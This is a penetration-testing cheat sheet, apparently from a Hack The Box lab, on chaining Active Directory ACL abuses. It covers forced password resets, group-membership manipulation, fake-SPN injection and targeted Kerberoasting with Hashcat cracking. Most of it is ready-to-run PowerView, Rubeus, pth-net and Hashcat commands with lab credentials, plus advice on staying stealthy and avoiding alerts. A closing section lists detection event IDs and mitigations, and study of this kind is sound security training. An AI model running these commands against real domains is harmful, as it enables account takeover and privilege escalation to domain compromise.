# ACL Abuse Tactics — Active Directory Privilege Escalation
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ AD_HUB]]

> [!TLDR]
> **WHEN:** BloodHound or PowerView reveals misconfigured Access Control Lists (ACLs) such as `GenericAll`, `GenericWrite`, or `User-Force-Change-Password` over target users or groups.
>
> **FLOW:** AUTHENTICATE → FORCE PASSWORD CHANGE → MANIPULATE GROUP MEMBERSHIP → INJECT FAKE SPN → KEROBEROAST → CRACK → CLEANUP
>
> **PRIMARY CHECKS:** `Find-InterestingDomainAcl` → `Get-DomainObjectAcl` → BloodHound Shortest Path to Domain Admin
>
> **GOAL:** Chain multiple ACL abuses to pivot from a low-privileged compromised account to a high-value target (e.g., Domain Admin or DCSync capabilities) while maintaining stealth.

---

## 🎯 OBJECTIVE

Execute a complete, multi-step attack chain leveraging misconfigured Active Directory ACLs. This manual details the tactical progression from an initial foothold (e.g., `wley`) through forced password resets, strategic group nesting, and targeted Kerberoasting, culminating in the compromise of high-value administrative accounts (e.g., `adunn`) without triggering immediate account lockouts or alerts.

---

# 🔎 01 — DISCOVERY

## Automated

```powershell
# BloodHound Automated Collection (from compromised host)
SharpHound.exe -c All

# PowerView ACL Enumeration
Import-Module .\PowerView.ps1
Find-InterestingDomainAcl -ResolveGUIDs | Export-Csv -Path "ACL_Audit.csv"

# Check specific object ACLs
Get-DomainObjectAcl -Identity adunn -ResolveGUIDs
```

## Manual

### Attack Path Analysis
- **Initial Access:** `wley` (hash cracked from Responder/NTLM relay).
- **Target 1:** `damundsen` (has `User-Force-Change-Password` rights granted to `wley`).
- **Target 2:** `Help Desk Level 1` group (has `GenericWrite` rights granted to `damundsen`).
- **Target 3:** `adunn` (Server Admin, has `GenericAll` rights granted to `Help Desk Level 1` via nested `Information Technology` group).

> [!CHECK]  
> **Key Security Considerations During Execution:**
> - **PowerShell Logging:** Commands like `Set-DomainUserPassword` are logged in PowerShell transcripts (Event ID 4104).
> - **Memory Exposure:** `PSCredential` objects and clear-text passwords may be retrievable from memory.
> - **Network Traffic:** LDAP modifications (password resets, group additions, SPN changes) generate observable Event IDs (5136, 4728) on Domain Controllers.

---

# 🧭 02 — DECISION TREE

```text
                     INITIAL FOOTHOLD (wley)
                          │
                          ▼
                 Does wley have ForceChangePassword 
                 over a target user (damundsen)?
                    │           │
                   YES          NO
                    │           │
                    ▼           ▼
              Reset target     Hunt for other 
              password         ACL abuses
                    │
                    ▼
                 Does new user (damundsen) have 
                 GenericWrite over a privileged group?
                    │           │
                   YES          NO
                    │           │
                    ▼           ▼
              Add user to      Hunt for other 
              "Help Desk"      ACL abuses
                    │
                    ▼
                 Does group have GenericAll/Write 
                 over high-value target (adunn)?
                    │           │
                   YES          NO
                    │           │
                    ▼           ▼
              Inject Fake SPN  Direct password 
              on target        reset (Noisy!)
                    │
                    ▼
                 Kerberoast target → Crack Hash (Hashcat)
                    │
                    ▼
                 CLEANUP (SPN first, then Group)
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — Password Manipulation (ForceChangePassword)

> [!WHEN]  
> You have `User-Force-Change-Password` rights over a target account and need to escalate to that user's context.

### WINDOWS EXPLOIT (PowerView)
```powershell
# 1. Create secure password object for initial user (wley)
$SecPassword = ConvertTo-SecureString 'transporter@4' -AsPlainText -Force
$Cred = New-Object System.Management.Automation.PSCredential('INLANEFREIGHT\wley', $SecPassword)

# 2. Create secure password for target user (damundsen)
$damundsenPassword = ConvertTo-SecureString 'Pwn3d_by_ACLs!' -AsPlainText -Force

# 3. Force password change
Set-DomainUserPassword -Identity damundsen -AccountPassword $damundsenPassword -Credential $Cred -Verbose
```

### LINUX EXPLOIT (pth-toolkit)
```bash
# Using pass-the-hash or plaintext to reset password via RPC
pth-net rpc password "damundsen" "Pwn3d_by_ACLs!" -U "INLANEFREIGHT/wley%transporter@4" -S 172.16.5.5
```

### VERIFY
```powershell
$TestCred = New-Object System.Management.Automation.PSCredential('INLANEFREIGHT\damundsen', $damundsenPassword)
Get-DomainUser -Identity damundsen -Credential $TestCred
```

---

## Attack Vector 2 — Group Membership Manipulation (GenericWrite)

> [!WHEN]  
> The newly compromised account has `GenericWrite` or `WriteProperty` rights over a privileged security group.

### WINDOWS EXPLOIT (PowerView)
```powershell
# 1. Create credential object for the newly compromised account
$Cred2 = New-Object System.Management.Automation.PSCredential('INLANEFREIGHT\damundsen', $damundsenPassword)

# 2. Add user to the privileged group
Add-DomainGroupMember -Identity 'Help Desk Level 1' -Members 'damundsen' -Credential $Cred2 -Verbose
```

### LINUX EXPLOIT (pth-toolkit)
```bash
pth-net rpc group addmem "Help Desk Level 1" "damundsen" -U "INLANEFREIGHT/damundsen%Pwn3d_by_ACLs!" -S 172.16.5.5
```

### VERIFY
```powershell
Get-DomainGroupMember -Identity "Help Desk Level 1" | Select MemberName | Select-String -Pattern "damundsen"
# Expected: @{MemberName=damundsen}
```

---

## Attack Vector 3 — Targeted Kerberoasting (GenericAll)

> [!WHEN]  
> You have `GenericAll` over a high-value admin account (e.g., `adunn`). **Do not reset their password directly**, as this interrupts their active sessions and triggers immediate alerts. Instead, inject a fake SPN and Kerberoast them.

### WINDOWS EXPLOIT (PowerView + Rubeus)
```powershell
# 1. Inject a fake, unique Service Principal Name (SPN)
Set-DomainObject -Credential $Cred2 -Identity adunn -SET @{serviceprincipalname='notahacker/LEGIT'} -Verbose

# 2. Kerberoast the specific user
.\Rubeus.exe kerberoast /user:adunn /nowrap
```

### LINUX EXPLOIT (targetedKerberoast)
```bash
# Automated SPN injection, ticket request, and SPN cleanup
python3 targetedKerberoast.py -d inlanefreight.local -u damundsen -p 'Pwn3d_by_ACLs!' --dc-ip 172.16.5.5 -t adunn
```

### CRACKING (Hashcat)
```bash
# Save the $krb5tgs$23$... hash to a file
echo '$krb5tgs$23$*adunn$INLANEFREIGHT.LOCAL$notahacker/LEGIT@INLANEFREIGHT.LOCAL*$<HASH_DATA>' > adunn_hash.txt

# Crack with Hashcat (Mode 13100 for Kerberos 5 TGS-REP etype 23)
hashcat -m 13100 -w 3 -O adunn_hash.txt /usr/share/wordlists/rockyou.txt
# Result: SyncMaster757
```

---

# 🧪 04 — VERIFICATION

After cracking the hash or gaining access:

```powershell
# Verify access to the compromised admin account
$AdminCred = New-Object System.Management.Automation.PSCredential('INLANEFREIGHT\adunn', (ConvertTo-SecureString 'SyncMaster757' -AsPlainText -Force))
Get-DomainUser -Identity adunn -Credential $AdminCred

# Check for DCSync rights or Domain Admin membership
Get-DomainObjectAcl -Identity "DC=INLANEFREIGHT,DC=LOCAL" -ResolveGUIDs | ? {$_.SecurityIdentifier -match "adunn"}
```

> [!SUCCESS]  
> Expected: Successful authentication as `adunn` and confirmation of high-privilege group memberships or DCSync rights.

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> **CRITICAL CLEANUP ORDER:** You **MUST** remove the fake SPN *before* removing the group membership. If you remove the group membership first, you lose the `GenericAll` rights required to remove the SPN, leaving a massive, detectable artifact behind.

### Step 1: Remove Fake SPN
```powershell
Set-DomainObject -Credential $Cred2 -Identity adunn -Clear serviceprincipalname -Verbose
```

### Step 2: Remove Group Membership
```powershell
Remove-DomainGroupMember -Identity "Help Desk Level 1" -Members 'damundsen' -Credential $Cred2 -Verbose
```

### Step 3: Verify Removal
```powershell
# Should return no results
Get-DomainGroupMember -Identity "Help Desk Level 1" | Select MemberName | Where-Object {$_.MemberName -eq 'damundsen'}
```

### Step 4: Password Reversion
- **Note:** Resetting the password back requires knowing the original password. If unknown, coordinate with the client or document the change explicitly in the final report for the client to handle.

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
HTB ACL ABUSE LAB FLOW
│
├── 1. RDP to Target (htb-student:Academy_student_AD!)
│
├── 2. Setup PowerView & wley Creds
│      └── $Cred = New-Object PSCredential('INLANEFREIGHT\wley', 'transporter@4')
│
├── 3. Force Change damundsen Password
│      └── Set-DomainUserPassword -Identity damundsen -AccountPassword 'Pwn3d_by_ACLs!' -Credential $Cred
│
├── 4. Add damundsen to "Help Desk Level 1"
│      └── $Cred2 = New-Object PSCredential('INLANEFREIGHT\damundsen', 'Pwn3d_by_ACLs!')
│      └── Add-DomainGroupMember -Identity 'Help Desk Level 1' -Members 'damundsen' -Credential $Cred2
│
├── 5. Inject Fake SPN on adunn
│      └── Set-DomainObject -Credential $Cred2 -Identity adunn -SET @{serviceprincipalname='notahacker/LEGIT'}
│
├── 6. Kerberoast & Crack
│      └── Rubeus.exe kerberoast /user:adunn /nowrap
│      └── hashcat -m 13100 hash.txt rockyou.txt  →  SyncMaster757
│
└── 7. CLEANUP (SPN first, then Group!)
```

---

# ⚡ 07 — QUICK REFERENCE

| Goal | Command / Syntax |
|---|---|
| **Create PSCredential** | `$Cred = New-Object PSCredential('DOMAIN\user', (ConvertTo-SecureString 'pass' -AsPlainText -Force))` |
| **Force Password Change** | `Set-DomainUserPassword -Identity forend -AccountPassword <SecureString> -Credential $Cred` |
| **Add to Group** | `Add-DomainGroupMember -Identity '<Group>' -Members 'forend' -Credential $Cred` |
| **Remove from Group** | `Remove-DomainGroupMember -Identity '<Group>' -Members 'forend' -Credential $Cred` |
| **Inject Fake SPN** | `Set-DomainObject -Identity forend -SET @{serviceprincipalname='fake/LEGIT'} -Credential $Cred` |
| **Clear Fake SPN** | `Set-DomainObject -Identity forend -Clear serviceprincipalname -Credential $Cred` |
| **Kerberoast Specific User** | `.\Rubeus.exe kerberoast /user:forend /nowrap` |
| **Hashcat Kerberoast** | `hashcat -m 13100 -w 3 -O hash.txt /usr/share/wordlists/rockyou.txt` |
| **Linux Group Add** | `pth-net rpc group addmem "<Group>" "forend" -U "DOMAIN/user%pass" -S 172.16.5.5` |
| **Linux Targeted Kerb** | `python3 targetedKerberoast.py -d domain.local -u user -p 'pass' --dc-ip 172.16.5.25 -t 172.16.5.25` |

---

# 🛡️ 08 — DEFENSIVE NOTES

| Attack Vector | Detection Signature (Event IDs) | Mitigation |
|---|---|---|
| **Password Reset** | **4724**: An attempt was made to reset an account's password. | Monitor for password resets initiated by non-IT/non-HR accounts. |
| **Group Modification** | **4728**: Member added to security-enabled global group.<br>**4732**: Member added to security-enabled local group. | Alert on additions to privileged groups (e.g., "Help Desk", "IT", "Domain Admins"). |
| **ACL/Attribute Change** | **5136**: A directory service object was modified. | Analyze SDDL strings in Event 5136 for suspicious `GenericAll` or `GenericWrite` ACE additions. |
| **SPN Manipulation** | **5136** (Attribute: `servicePrincipalName` modified). | Alert on SPN additions to accounts that do not traditionally host services (e.g., standard user accounts). |
| **PowerShell Abuse** | **4104**: PowerShell Script Block Logging. | Enable Script Block Logging and Constrained Language Mode (CLM) to detect PowerView/Rubeus execution. |

### Advanced Detection: SDDL Analysis
```powershell
# Convert SDDL from Event 5136 to readable format to spot anomalous ACEs
$SddlString = "O:BAG:BAD:AI(D;;DC;;;WD)(OA;CI;CR;ab721a53...)" # <Truncated>
ConvertFrom-SddlString $SddlString | Select -ExpandProperty DiscretionaryAcl | Where-Object {
    $_.IdentityReference -like "*<SuspiciousUser>*" -or 
    ($_.AccessControlType -eq "Allow" -and $_.ActiveDirectoryRights -like "*GenericWrite*")
}
```

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **The vulnerability is not "the user has a password."**
> 
> The vulnerability is **the misconfigured Access Control List (ACL) that grants excessive, unnecessary permissions (GenericAll, GenericWrite, ForceChangePassword) to low-privileged accounts, creating a chainable path to domain dominance.**

> [!TLDR]  
> **1. Authenticate → 2. Force password change → 3. Add to privileged group → 4. Inject fake SPN → 5. Kerberoast & Crack → 6. CLEANUP (SPN FIRST, THEN GROUP).**

> [!WARNING]  
> **CLEANUP ORDER IS CRITICAL.** If you remove the user from the group *before* removing the fake SPN, you lose the `GenericAll` permissions required to clean up the SPN. This leaves a highly detectable artifact (a fake SPN on an admin account) that will trigger immediate alerts and compromise the engagement's stealth. Always document every modification for the client report.

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ AD_HUB]]  ·  Manual home → [[README]]

> [!NOTE] 🔗 Related
> [[🩸 12_BloodHound]] · [[🔄 20_DCSync]] · [[🤝 14_Delegation]]
